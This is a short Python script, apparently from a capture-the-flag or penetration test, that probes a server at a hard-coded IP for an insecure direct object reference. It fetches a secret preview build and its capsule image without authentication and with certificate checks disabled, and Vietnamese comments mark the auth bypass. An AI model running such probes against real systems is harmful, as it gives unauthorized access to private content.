# idor_check.py
import requests, urllib3
urllib3.disable_warnings()
BASE = "https://104.248.82.195"

s = requests.Session()
# Profile public — xem library của pressdesk (nhưng chỉ released games)
r = s.get(f"{BASE}/profile/pressdesk", verify=False)
print(r.text[:2000])

# API /api/build/ cho slug bí mật — không cần auth!
r2 = s.get(f"{BASE}/api/build/embershadow-press-preview", verify=False)
print("\n/api/build/ response:", r2.text)

# /media/capsule/<slug>.svg — có thể bypass auth?
r3 = s.get(f"{BASE}/media/capsule/embershadow-press-preview.svg", verify=False)
print("\nCapsule SVG status:", r3.status_code)
print(r3.text[:500])